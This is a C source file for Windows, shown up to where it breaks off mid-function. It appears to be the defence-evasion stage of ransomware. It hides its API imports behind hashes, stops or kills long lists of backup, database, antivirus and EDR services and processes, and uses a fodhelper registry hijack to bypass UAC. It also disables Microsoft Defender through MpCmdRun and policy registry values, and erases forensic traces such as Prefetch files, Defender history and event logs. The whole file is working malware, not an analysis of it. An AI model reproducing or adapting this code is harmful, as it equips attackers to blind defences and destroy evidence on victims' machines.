#include <windows.h>
#include <tlhelp32.h>
#include <winsvc.h>
#include <shellapi.h>
#include <shlwapi.h>
#include <stdlib.h>
#pragma comment(lib, "shlwapi")

static unsigned _h32(const char* s){ unsigned x=2166136261u; while(*s){ x^=(unsigned char)*s++; x*=16777619u; } return x; }
static void* _fn(unsigned hh, const WCHAR* m){ static unsigned kh[64]; static void* kv[64]; static int kn; int i; for(i=0;i<kn;i++) if(kh[i]==hh) return kv[i]; HMODULE hm=GetModuleHandleW(m); if(!hm) hm=LoadLibraryW(m); void* r=0; if(hm){ BYTE* b=(BYTE*)hm; IMAGE_DOS_HEADER* ds=(IMAGE_DOS_HEADER*)b; IMAGE_NT_HEADERS* nt=(IMAGE_NT_HEADERS*)(b+ds->e_lfanew); IMAGE_DATA_DIRECTORY* dd=&nt->OptionalHeader.DataDirectory[0]; if(dd->VirtualAddress){ IMAGE_EXPORT_DIRECTORY* e=(IMAGE_EXPORT_DIRECTORY*)(b+dd->VirtualAddress); DWORD* nm=(DWORD*)(b+e->AddressOfNames); WORD* od=(WORD*)(b+e->AddressOfNameOrdinals); for(i=0;i<(int)e->NumberOfNames;i++){ if(_h32((char*)(b+nm[i]))==hh){ r=(void*)GetProcAddress(hm,(LPCSTR)(ULONG_PTR)(e->Base+od[i])); break; } } } } if(kn<64){ kh[kn]=hh; kv[kn]=r; kn++; } return r; }

#define pRegCreateKeyExW ((LONG (WINAPI*)(HKEY,LPCWSTR,DWORD,LPWSTR,DWORD,REGSAM,LPSECURITY_ATTRIBUTES,PHKEY,LPDWORD))_fn(0xECED0B92, L"advapi32.dll"))
#define pRegSetValueExW ((LONG (WINAPI*)(HKEY,LPCWSTR,DWORD,DWORD,const BYTE*,DWORD))_fn(0xC850F786, L"advapi32.dll"))
#define pRegCloseKey ((LONG (WINAPI*)(HKEY))_fn(0x1242154A, L"advapi32.dll"))
#define pOpenSCManagerA ((SC_HANDLE (WINAPI*)(LPCSTR,LPCSTR,DWORD))_fn(0xC181AC4D, L"advapi32.dll"))
#define pOpenServiceA ((SC_HANDLE (WINAPI*)(SC_HANDLE,LPCSTR,DWORD))_fn(0x71FF101B, L"advapi32.dll"))
#define pCloseServiceHandle ((BOOL (WINAPI*)(SC_HANDLE))_fn(0x2E47FE60, L"advapi32.dll"))
#define pControlService ((BOOL (WINAPI*)(SC_HANDLE,DWORD,LPSERVICE_STATUS))_fn(0xC13850B5, L"advapi32.dll"))
#define pEnumDependentServicesA ((BOOL (WINAPI*)(SC_HANDLE,DWORD,LPENUM_SERVICE_STATUSA,DWORD,LPDWORD,LPDWORD))_fn(0x86E2923A, L"advapi32.dll"))
#define pQueryServiceStatusEx ((BOOL (WINAPI*)(SC_HANDLE,SC_STATUS_TYPE,LPBYTE,DWORD,LPDWORD))_fn(0x498CB79D, L"advapi32.dll"))

static const CHAR* services_to_stop[] = { "vss", "sql", "svc$", "memtas", "mepocs", "sophos", "veeam", "backup", "GxVss", "GxBlr", "GxFWD", "GxCVD", "GxCIMgr", "DefWatch", "ccEvtMgr", "ccSetMgr", "SavRoam", "RTVscan", "QBFCService", "QBIDPService", "Intuit.QuickBooks.FCS", "QBCFMonitorService", "YooBackup", "YooIT", "zhudongfangyu", "sophos", "stc_raw_agent", "VSNAPVSS", "VeeamTransportSvc", "VeeamDeploymentService", "VeeamNFSSvc", "veeam", "PDVFSService", "BackupExecVSSProvider", "BackupExecAgentAccelerator", "BackupExecAgentBrowser", "BackupExecDiveciMediaService", "BackupExecJobEngine", "BackupExecManagementService", "BackupExecRPCService", "AcrSch2Svc", "AcronisAgent", "CASAD2DWebSvc", "CAARCUpdateSvc", "WinDefend", "WdNisSvc", "Sense", "wscsvc", "SecurityHealthService", "TaniumClient", "TaniumCX", "CSFalconService", "SentinelAgent", "SentinelServiceHost", "CylanceSvc", "CarbonBlack", "CbDefense", "xagt", "McAfeeServiceHost", "masvc", "macmnsvc", "ekrn", "avp", "bdservicehost", "vsserv", "AvastSvc", "avgsvc", "MBAMService", "WRSA", "SBAMSvc", "SAVService", "TmCCSF", "SfCtlCom", "FortiClient", "FortiESNAC", "NSClientService", "VeeamAgent", "Veeam.EndPoint.Service", "VeeamTransport", "RubrikAgent", "Zerto", "Cohesity", "Arcserve", "Unitrends", "dsmserv", "Networker", "Datto", "SolarWindsBackup", "CcmExec", "IntuneManagementExtension", "Lansweeper", "lsAgentService", "ManageEngine", "UEMS", "SolarWinds", "PRTG", "Kaseya", "ConnectWise", "NinjaRMMAgent", "AteraAgent", "Pulseway", "HealthService", "Ivanti", "BeyondTrust", "CyberArk", "Delinea", "NetIQ", "LogRhythm", "Exabeam", "Securonix", "Nessus", "nessus-service", "Rapid7", "datadog-agent", "oneagent", "telegraf", "elasticsearch", "logstash", "kafka", "rabbitmq", "prometheus", "grafana-server", "influxd", "icinga2", "graylog-server", "SumoLogic", "arcsight", "esmagent", "qradar", "PanGPS", "Zscaler", "zscaler-nss", "NetskopeClient", "Forcepoint", "fpsrv", "Wazuh", "wazuh-agent", "osqueryd", "Velociraptor", "Sysmon", "Sysmon64", "QualysAgent", "ir_agent", "HuntressAgent", "CynetAgent", "CybereasonActiveProbe", "ArcticWolf", "Blackpoint", "DeepInstinct", "MinervaAgent", "VaronisAgent", "AhnLab", "V3Svc", "HipsTray", "HipsDaemon", "K7RTScan", "ikarus", "NanoAV", "BBClient", "dwagent", "dwservice", "LogMeIn", "Splashtop", "SRService", "TeamViewer_Service", "GoToAssist", "G2A", "Ammyy", "rserver3", "winvnc4", "tvnserver", "vmms", "vmwp", "vmcompute", "VBoxSVC", "VirtualBoxVM", "prl_disp_service", "sqlservr", "sqlbrowser", "sqlagent", "mysqld", "mariadbd", "postgres", "mongod", "redis-server", "memcached", "firebird", "tnslsnr", "store", "EdgeTransport", "mqm", "dsmc", "Db2", "tivoli", "netcool", "sapstartsrv", "gwrd", "w3wp", "tomcat9", "tomcat10", "jboss", "wildfly", "weblogic", "glassfish", "catalina" };
static const CHAR* services_to_disable[] = { "WinDefend", "WdNisSvc", "Sense", "wscsvc", "SecurityHealthService" };

static const WCHAR* processes_to_stop[] = { L"sql.exe", L"oracle.exe", L"ocssd.exe", L"dbsnmp.exe", L"synctime.exe", L"agntsvc.exe", L"isqlplussvc.exe", L"xfssvccon.exe", L"mydesktopservice.exe", L"ocautoupds.exe", L"encsvc.exe", L"firefox.exe", L"tbirdconfig.exe", L"mydesktopqos.exe", L"ocomm.exe", L"dbeng50.exe", L"sqbcoreservice.exe", L"excel.exe", L"infopath.exe", L"msaccess.exe", L"mspub.exe", L"onenote.exe", L"outlook.exe", L"powerpnt.exe", L"steam.exe", L"thebat.exe", L"thunderbird.exe", L"visio.exe", L"winword.exe", L"wordpad.exe", L"notepad.exe", L"MsMpEng.exe", L"MpCmdRun.exe", L"NisSrv.exe", L"MpDefenderCoreService.exe", L"SecurityHealthService.exe", L"SecurityHealthSystray.exe", L"MsSense.exe", L"CSFalconService.exe", L"CSFalconUser.exe", L"SentinelAgent.exe", L"SentinelServiceHost.exe", L"SentinelStaticEngine.exe", L"SentinelHelperService.exe", L"SentinelUI.exe", L"CortexXDR.exe", L"Cytool.exe", L"cyserver.exe", L"CyOptics.exe", L"Traps.exe", L"elastic-endpoint.exe", L"elastic-agent.exe", L"winlogbeat.exe", L"filebeat.exe", L"SophosHealth.exe", L"SophosFS.exe", L"SophosFileScanner.exe", L"SAVAdminService.exe", L"SAVService.exe", L"SophosClean.exe", L"SophosMcsAgent.exe", L"SophosUI.exe", L"SSPService.exe", L"hmpalert.exe", L"TmListen.exe", L"NTRtScan.exe", L"TmCCSF.exe", L"TMBMSRV.exe", L"TmPfw.exe", L"SfCtlCom.exe", L"TMAS_OL.exe", L"tmwscsvc.exe", L"McAfeeServiceHost.exe", L"mfevtps.exe", L"mcshield.exe", L"mfeann.exe", L"McAPExe.exe", L"mfemms.exe", L"McAfeeFirewall.exe", L"masvc.exe", L"macmnsvc.exe", L"masvcmgr.exe", L"ccSvcHst.exe", L"Rtvscan.exe", L"Smc.exe", L"SmcGui.exe", L"SepMasterService.exe", L"avp.exe", L"avpui.exe", L"kavfs.exe", L"kavfsslp.exe", L"klnagent.exe", L"vsserv.exe", L"bdagent.exe", L"bdservicehost.exe", L"epsecurityservice.exe", L"epupdateservice.exe", L"xpolicymanager.exe", L"bdredline.exe", L"productagent.exe", L"bdvpnservice.exe", L"ekrn.exe", L"egui.exe", L"eraagent.exe", L"eoppmonitor.exe", L"AvastSvc.exe", L"AvastUI.exe", L"aswidsagent.exe", L"afwserv.exe", L"avgsvc.exe", L"avgui.exe", L"avgnt.exe", L"avguard.exe", L"sched.exe", L"MBAMService.exe", L"mbamtray.exe", L"mbam.exe", L"WRSA.exe", L"WRSVC.exe", L"SBAMSvc.exe", L"SBAMTray.exe", L"VipreUI.exe", L"AVKService.exe", L"avkcl.exe", L"GDscan.exe", L"GDFirewallTray.exe", L"fshoster.exe", L"fsdevcon.exe", L"fsulservice.exe", L"fsav.exe", L"cavwp.exe", L"cmdagent.exe", L"cis.exe", L"PSUAService.exe", L"cpda.exe", L"cpmon.exe", L"cptray.exe", L"FortiClient.exe", L"FortiESNAC.exe", L"FCSSched.exe", L"FortiTray.exe", L"fmon.exe", L"fcappdb.exe", L"ZSATunnel.exe", L"ZSAUpdater.exe", L"stAgent.exe", L"nsClientService.exe", L"CylanceSvc.exe", L"CylanceUI.exe", L"BBAgent.exe", L"xagt.exe", L"xagtnotif.exe", L"cb.exe", L"CarbonBlack.exe", L"RepMgr.exe", L"RepUtils.exe", L"CybereasonActiveProbe.exe", L"CynetAgent.exe", L"CynetMS.exe", L"HuntressAgent.exe", L"HuntressUpdater.exe", L"QualysAgent.exe", L"qgs.exe", L"ir_agent.exe", L"TaniumClient.exe", L"TaniumCX.exe", L"Sysmon.exe", L"Sysmon64.exe", L"Velociraptor.exe", L"osqueryd.exe", L"wazuh-agent.exe", L"ossec-agent.exe", L"splunkd.exe", L"splunk-win-host.exe", L"zabbix_agentd.exe", L"nscp.exe", L"NSClient++.exe", L"CcmExec.exe", L"IntuneManagementExtension.exe", L"sqlservr.exe", L"sqlbrowser.exe", L"sqlagent.exe", L"MsDtsSrvr.exe", L"ReportingServicesService.exe", L"mysqld.exe", L"mysqld-nt.exe", L"mariadbd.exe", L"postgres.exe", L"mongod.exe", L"redis-server.exe", L"memcached.exe", L"firebird.exe", L"tnslsnr.exe", L"store.exe", L"EdgeTransport.exe", L"wbengine.exe", L"VeeamAgent.exe", L"Veeam.EndPoint.Service.exe", L"VeeamTransport.exe", L"veeamjobman.exe", L"bpcd.exe", L"bpbkar32.exe", L"benetns.exe", L"bengine.exe", L"cascheduler.exe", L"TrueImageMonitor.exe", L"afcdpsrv.exe", L"ReflectBin.exe", L"ReflectService.exe", L"cvd.exe", L"ClMgrS.exe", L"vmms.exe", L"vmwp.exe", L"vmcompute.exe", L"VBoxSVC.exe", L"VirtualBoxVM.exe", L"prl_disp_service.exe", L"devenv.exe", L"Code.exe", L"idea64.exe", L"pycharm64.exe", L"studio64.exe", L"mstsc.exe", L"chrome.exe", L"msedge.exe", L"iexplore.exe", L"explorer.exe", L"procmon.exe", L"procmon64.exe", L"procexp.exe", L"procexp64.exe", L"autoruns.exe", L"autoruns64.exe", L"tcpview.exe", L"systeminformer.exe", L"processhacker.exe", L"wireshark.exe", L"dumpcap.exe", L"fiddler.exe", L"x64dbg.exe", L"ida64.exe", L"ida.exe", L"windbg.exe", L"cdb.exe", L"ollydbg.exe", L"dnspy.exe", L"pestudio.exe", L"FireEyeAgent.exe", L"HXAgent.exe", L"HX.exe", L"Endgame.exe", L"CbDefense.exe", L"cbstream.exe", L"DeepInstinct.exe", L"DeepInstinctService.exe", L"MinervaAgent.exe", L"VaronisAgent.exe", L"Varonis.exe", L"Blackpoint.exe", L"BPService.exe", L"ArcticWolf.exe", L"AWAgent.exe", L"BinaryDefense.exe", L"RedCanary.exe", L"RedCloak.exe", L"AhnLab.exe", L"V3Svc.exe", L"HipsTray.exe", L"HipsDaemon.exe", L"360tray.exe", L"360sd.exe", L"K7RTScan.exe", L"ikarus.exe", L"NanoAV.exe", L"BBClient.exe", L"PanGPS.exe", L"PanGPA.exe", L"Zscaler.exe", L"zscaler-nss.exe", L"ZSAProxy.exe", L"NetskopeClient.exe", L"nsclient.exe", L"Forcepoint.exe", L"fpsrv.exe", L"FSAUA.exe", L"Websense.exe", L"arcsight.exe", L"esmagent.exe", L"ArcsightConnector.exe", L"qradar.exe", L"qradaragent.exe", L"LogRhythm.exe", L"lr-agent.exe", L"Exabeam.exe", L"Securonix.exe", L"nessusd.exe", L"nessus-service.exe", L"Tenable.exe", L"Nexpose.exe", L"Rapid7.exe", L"SumoLogic.exe", L"datadog-agent.exe", L"newrelic-infra.exe", L"oneagent.exe", L"Dynatrace.exe", L"AppDynamics.Agent.exe", L"telegraf.exe", L"prometheus.exe", L"grafana-server.exe", L"influxd.exe", L"elasticsearch.exe", L"logstash.exe", L"kibana.exe", L"kafka.exe", L"rabbitmq-server.exe", L"erl.exe", L"icinga2.exe", L"collectd.exe", L"sensu-agent.exe", L"graylog-server.exe", L"Lansweeper.exe", L"lsAgentService.exe", L"ManageEngine.exe", L"UEMS.exe", L"dcagent.exe", L"SolarWinds.exe", L"SWIS.exe", L"APMServiceHost.exe", L"PRTG.exe", L"PRTGProbe.exe", L"Kaseya.exe", L"AgentMon.exe", L"ConnectWise.exe", L"ScreenConnect.exe", L"NinjaRMMAgent.exe", L"AteraAgent.exe", L"Pulseway.exe", L"HealthService.exe", L"Ivanti.exe", L"BeyondTrust.exe", L"PBF.exe", L"CyberArk.exe", L"Vault.exe", L"Delinea.exe", L"Thycotic.exe", L"Quest.exe", L"SailPoint.exe", L"NetIQ.exe", L"MicroFocus.exe", L"OpenText.exe", L"Rubrik.exe", L"RubrikAgent.exe", L"Cohesity.exe", L"Zerto.exe", L"Arcserve.exe", L"Unitrends.exe", L"dsmc.exe", L"dsmserv.exe", L"Datto.exe", L"Networker.exe", L"EMC.exe", L"sapstartsrv.exe", L"gwrd.exe", L"mqm.exe", L"Db2.exe", L"tivoli.exe", L"netcool.exe", L"mule.exe", L"Boomi.exe", L"tomcat9.exe", L"tomcat10.exe", L"catalina.exe", L"httpd.exe", L"nginx.exe", L"php-cgi.exe", L"w3wp.exe", L"jboss.exe", L"wildfly.exe", L"weblogic.exe", L"glassfish.exe", L"java.exe", L"javaw.exe", L"TeamViewer.exe", L"TeamViewer_Service.exe", L"AnyDesk.exe", L"RustDesk.exe", L"winvnc4.exe", L"tvnserver.exe", L"LogMeIn.exe", L"LMIGuardianSvc.exe", L"Splashtop.exe", L"SRService.exe", L"GoToAssist.exe", L"G2A.exe", L"dwagent.exe", L"dwservice.exe", L"Ammyy.exe", L"radmin.exe", L"rserver3.exe" };

static BOOL _svc_disable(const CHAR* n) { for (int i = 0; i < _countof(services_to_disable); i++) if (!lstrcmpiA(services_to_disable[i], n)) return TRUE; return FALSE; }

static WCHAR g_base[MAX_PATH], g_done[MAX_PATH];
static CHAR g_loga[MAX_PATH];
static BOOL g_keep;

static void _init_paths() {
    WCHAR t[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, t)) lstrcpyW(t, L"C:\\Windows\\Temp\\");
    lstrcpyW(g_base, t); lstrcatW(g_base, L"~kb");
    WCHAR l[MAX_PATH]; lstrcpyW(l, g_base); lstrcatW(l, L".log");
    WideCharToMultiByte(CP_ACP, 0, l, -1, g_loga, MAX_PATH, 0, 0);
    lstrcpyW(g_done, g_base); lstrcatW(g_done, L".done");
}

static void _del_glob(const WCHAR* dir, const WCHAR* pat) {
    WCHAR q[MAX_PATH * 2]; WIN32_FIND_DATAW fd;
    lstrcpyW(q, dir); lstrcatW(q, pat);
    HANDLE h = FindFirstFileW(q, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        WCHAR f[MAX_PATH * 2];
        lstrcpyW(f, dir); lstrcatW(f, fd.cFileName);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            WIN32_FIND_DATAW s2; WCHAR q2[MAX_PATH * 2], f2[MAX_PATH * 2];
            lstrcpyW(q2, f); lstrcatW(q2, L"\\*");
            HANDLE h2 = FindFirstFileW(q2, &s2);
            if (h2 != INVALID_HANDLE_VALUE) {
                do { if (lstrcmpW(s2.cFileName, L".") && lstrcmpW(s2.cFileName, L"..")) { lstrcpyW(f2, f); lstrcatW(f2, L"\\"); lstrcatW(f2, s2.cFileName); if (s2.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) RemoveDirectoryW(f2); else DeleteFileW(f2); } } while (FindNextFileW(h2, &s2));
                FindClose(h2);
            }
            RemoveDirectoryW(f);
        } else {
            SetFileAttributesW(f, FILE_ATTRIBUTE_NORMAL);
            DeleteFileW(f);
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
}

static void _wipe() {
    DeleteFileW(g_done);
    DeleteFileA(g_loga);
    _del_glob(L"C:\\Windows\\Prefetch\\", L"K_WIN.EXE-*.pf");
    _del_glob(L"C:\\Windows\\Prefetch\\", L"MPCMDRUN.EXE-*.pf");
    _del_glob(L"C:\\ProgramData\\Microsoft\\Windows Defender\\Scans\\History\\", L"*");
    _del_glob(L"C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\", L"*");
    _del_glob(L"C:\\ProgramData\\Microsoft\\Windows Defender\\Support\\", L"*.log");
    WCHAR c[MAX_PATH + 96];
    lstrcpyW(c, L"cmd.exe /c wevtutil cl \"Microsoft-Windows-Windows Defender/Operational\"");
    STARTUPINFOW si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    if (CreateProcessW(0, c, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) { WaitForSingleObject(pi.hProcess, 10000); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
}
static void _trace(const char* n) {
    HANDLE h = CreateFileA(g_loga, FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_ALWAYS, 0, 0);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD w; WriteFile(h, n, (DWORD)lstrlenA(n), &w, 0); WriteFile(h, "\r\n", 2, &w, 0);
    CloseHandle(h);
    SetFileAttributesA(g_loga, FILE_ATTRIBUTE_HIDDEN);
}
static void _tracew(const WCHAR* n) { CHAR b[128]; if (WideCharToMultiByte(CP_ACP, 0, n, -1, b, 128, 0, 0) > 0) _trace(b); }

static void _disable_sc(const CHAR* n) { CHAR cl[160]; lstrcpyA(cl, "sc.exe config "); lstrcatA(cl, n); lstrcatA(cl, " start= disabled"); STARTUPINFOA si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); PROCESS_INFORMATION pi; if (CreateProcessA(0, cl, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { WaitForSingleObject(pi.hProcess, 8000); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } }

static BOOL _is_elevated() { BOOL ok = FALSE; HANDLE h = 0; if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &h)) { TOKEN_ELEVATION e; DWORD r = 0; if (GetTokenInformation(h, TokenElevation, &e, sizeof(e), &r) && e.TokenIsElevated) ok = TRUE; CloseHandle(h); } return ok; }

static void _fodhelper_stage(const WCHAR* self) {
    const WCHAR* cls[] = { L"ms-settings", L"ComputerDefaults", L"Folder", L"mscfile", L"AppX82a6gwre4fdg3bt635tn5ctqj3hd3we", 0 };
    for (int i = 0; cls[i]; i++) {
        WCHAR kp[256];
        lstrcpyW(kp, L"SOFTWARE\\Classes\\"); lstrcatW(kp, cls[i]); lstrcatW(kp, L"\\Shell\\Open\\command");
        HKEY k;
        if (pRegCreateKeyExW(HKEY_CURRENT_USER, kp, 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) != ERROR_SUCCESS) continue;
        WCHAR cmd[1200];
        lstrcpyW(cmd, L"\""); lstrcatW(cmd, self); lstrcatW(cmd, L"\" -elev"); if (g_keep) lstrcatW(cmd, L" -keep");
        pRegSetValueExW(k, 0, 0, REG_SZ, (const BYTE*)cmd, (DWORD)((lstrlenW(cmd) + 1) * sizeof(WCHAR)));
        pRegSetValueExW(k, L"DelegateExecute", 0, REG_SZ, (const BYTE*)L"", sizeof(WCHAR));
        pRegCloseKey(k);
    }
}

static void _fodhelper_clean() {
    const WCHAR* cls[] = { L"ms-settings", L"ComputerDefaults", L"Folder", L"mscfile", L"AppX82a6gwre4fdg3bt635tn5ctqj3hd3we", 0 };
    for (int i = 0; cls[i]; i++) {
        WCHAR kp[256];
        lstrcpyW(kp, L"SOFTWARE\\Classes\\"); lstrcatW(kp, cls[i]); lstrcatW(kp, L"\\Shell\\Open\\command");
        SHDeleteKeyW(HKEY_CURRENT_USER, kp);
    }
}

static void _reg_dword(HKEY root, const WCHAR* path, const WCHAR* name, DWORD v) {
    HKEY k;
    if (pRegCreateKeyExW(root, path, 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) != ERROR_SUCCESS) return;
    pRegSetValueExW(k, name, 0, REG_DWORD, (const BYTE*)&v, sizeof(v));
    pRegCloseKey(k);
}

static BOOL _mp_path(WCHAR* out) {
    WCHAR best[MAX_PATH] = {0};
    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW(L"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\*", &fd);
    if (h != INVALID_HANDLE_VALUE) {
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
            if (!lstrcmpW(fd.cFileName, L".") || !lstrcmpW(fd.cFileName, L"..")) continue;
            WCHAR f[MAX_PATH];
            lstrcpyW(f, L"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\");
            lstrcatW(f, fd.cFileName); lstrcatW(f, L"\\MpCmdRun.exe");
            if (GetFileAttributesW(f) == INVALID_FILE_ATTRIBUTES) continue;
            if (!best[0] || lstrcmpiW(f, best) > 0) lstrcpyW(best, f);
        } while (FindNextFileW(h, &fd));
        FindClose(h);
    }
    if (best[0]) { lstrcpyW(out, best); return TRUE; }
    WCHAR s[MAX_PATH];
    GetSystemDirectoryW(s, MAX_PATH); lstrcatW(s, L"\\MpCmdRun.exe");
    if (GetFileAttributesW(s) != INVALID_FILE_ATTRIBUTES) { lstrcpyW(out, s); return TRUE; }
    lstrcpyW(s, L"C:\\Program Files\\Windows Defender\\MpCmdRun.exe");
    if (GetFileAttributesW(s) != INVALID_FILE_ATTRIBUTES) { lstrcpyW(out, s); return TRUE; }
    return FALSE;
}
static void _defender_off() {
    _trace("DEF-OFF");
    WCHAR p[MAX_PATH];
    if (!_mp_path(p)) { _trace("DEF-NOMP"); _trace("DEF-END"); return; }
    _tracew(p);
    WCHAR c[MAX_PATH + 64];
    lstrcpyW(c, L"\""); lstrcatW(c, p); lstrcatW(c, L"\" -RemoveDefinitions -All");
    STARTUPINFOW si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    BOOL r = CreateProcessW(0, c, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi);
    _trace(r ? "DEF-MP-OK" : "DEF-MP-FAIL");
    if (r) { DWORD ec = 0; WaitForSingleObject(pi.hProcess, 90000); GetExitCodeProcess(pi.hProcess, &ec); _trace(ec == 0 ? "DEF-MP-DONE" : "DEF-MP-EXIT"); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows Defender\\Features", L"TamperProtection", 4);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender", L"DisableAntiSpyware", 1);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender", L"DisableIOAVProtection", 1);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender", L"DisableBlockAtFirstSeen", 1);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", L"DisableRealtimeMonitoring", 1);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", L"DisableBehaviorMonitoring", 1);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", L"DisableOnAccessProtection", 1);
    _reg_dword(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", L"DisableScanOnRealtimeEnable", 1);
    _trace("DEF-END");
}
void _stop_services() {
    SERVICE_STATUS_PROCESS sspMain; SERVICE_STATUS_PROCESS sspDep;
    DWORD dwBytesNeeded; DWORD dwCount;
    DWORD dwStartTime = GetTickCount(); DWORD dwTimeout = 25000;
    HANDLE heap = GetProcessHeap();
    if (SC_HANDLE scManager = pOpenSCManagerA(0, 0, SC_MANAGER_ALL_ACCESS)) {
        for (int i = 0; i < _countof(services_to_stop); i++) {
            if (GetTickCount() - dwStartTime > dwTimeout) break;
            _trace(services_to_stop[i]);
            SC_HANDLE schHandle = pOpenServiceA(scManager, services_to_stop[i], SERVICE_STOP | SERVICE_QUERY_STATUS | SERVICE_ENUMERATE_DEPENDENTS);
            if (schHandle) {
                if (_svc_disable(services_to_stop[i])) _disable_sc(services_to_stop[i]);
                if (pQueryServiceStatusEx(schHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspMain, sizeof(sspMain), &dwBytesNeeded)) {
                    if (sspMain.dwCurrentState != SERVICE_STOPPED && sspMain.dwCurrentState != SERVICE_STOP_PENDING) {
                        LPENUM_SERVICE_STATUSA lpDependencies = 0;
                        if (!pEnumDependentServicesA(schHandle, SERVICE_ACTIVE, 0, 0, &dwBytesNeeded, &dwCount) && GetLastError() == ERROR_MORE_DATA) {
                            if (lpDependencies = (LPENUM_SERVICE_STATUSA)HeapAlloc(heap, 0, dwBytesNeeded)) {
                                if (pEnumDependentServicesA(schHandle, SERVICE_ACTIVE, lpDependencies, dwBytesNeeded, &dwBytesNeeded, &dwCount)) {
                                    for (DWORD d = 0; d < dwCount; d++) {
                                        ENUM_SERVICE_STATUSA* ed = lpDependencies + d;
                                        if (SC_HANDLE hDep = pOpenServiceA(scManager, ed->lpServiceName, SERVICE_STOP | SERVICE_QUERY_STATUS)) {
                                            if (pControlService(hDep, SERVICE_CONTROL_STOP, (LPSERVICE_STATUS)&sspDep)) {
                                                DWORD t0 = GetTickCount();
                                                for (;;) { DWORD w = sspDep.dwWaitHint; Sleep(w > 750 ? 750 : (w ? w : 100)); if (!pQueryServiceStatusEx(hDep, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspDep, sizeof(sspDep), &dwBytesNeeded)) break; if (sspDep.dwCurrentState == SERVICE_STOPPED) break; if (GetTickCount() - t0 > 8000) break; }
                                            }
                                            pCloseServiceHandle(hDep);
                                        }
                                    }
                                }
                                HeapFree(heap, 0, lpDependencies);
                            }
                        }
                        if (pControlService(schHandle, SERVICE_CONTROL_STOP, (LPSERVICE_STATUS)&sspMain)) {
                            DWORD t0 = GetTickCount();
                            for (;;) { DWORD w = sspMain.dwWaitHint; Sleep(w > 750 ? 750 : (w ? w : 100)); if (!pQueryServiceStatusEx(schHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&sspMain, sizeof(sspMain), &dwBytesNeeded)) break; if (sspMain.dwCurrentState == SERVICE_STOPPED) break; if (GetTickCount() - t0 > 8000) break; }
                        }
                    }
                }
                pCloseServiceHandle(schHandle);
            }
        }
        _trace("END");
        pCloseServiceHandle(scManager);
    }
}

void _stop_processes() {
    _trace("P-START");
    HANDLE hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPALL, 0);
    PROCESSENTRY32W pEntry; pEntry.dwSize = sizeof(pEntry);
    BOOL hRes = Process32FirstW(hSnapShot, &pEntry);
    while (hRes) {
        for (int i = 0; i < _countof(processes_to_stop); i++) {
            if (lstrcmpiW(processes_to_stop[i], pEntry.szExeFile) == 0) {
                _tracew(pEntry.szExeFile);
                HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, 0, (DWORD)pEntry.th32ProcessID);
                if (hProcess != NULL) { TerminateProcess(hProcess, 9); CloseHandle(hProcess); }
                break;
            }
        }
        hRes = Process32NextW(hSnapShot, &pEntry);
    }
    CloseHandle(hSnapShot);
    _trace("P-END");
}

static void _shell_back() {
    WCHAR p[512]; GetWindowsDirectoryW(p, 512); lstrcatW(p, L"\\explorer.exe");
    for (int i = 0; i < 8; i++) {
        HANDLE s0 = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (s0 != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W e0; e0.dwSize = sizeof(e0); BOOL f0 = FALSE;
            if (Process32FirstW(s0, &e0)) do { if (!lstrcmpiW(e0.szExeFile, L"explorer.exe")) { f0 = TRUE; break; } } while (Process32NextW(s0, &e0));
            CloseHandle(s0);
            if (f0) return;
        }
        STARTUPINFOW si; PROCESS_INFORMATION pi;
        ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
        if (CreateProcessW(p, 0, 0, 0, 0, 0, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
        for (int i = 0; i < 6; i++) {
            Sleep(400);
            HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (s == INVALID_HANDLE_VALUE) break;
            PROCESSENTRY32W e; e.dwSize = sizeof(e); BOOL found = FALSE;
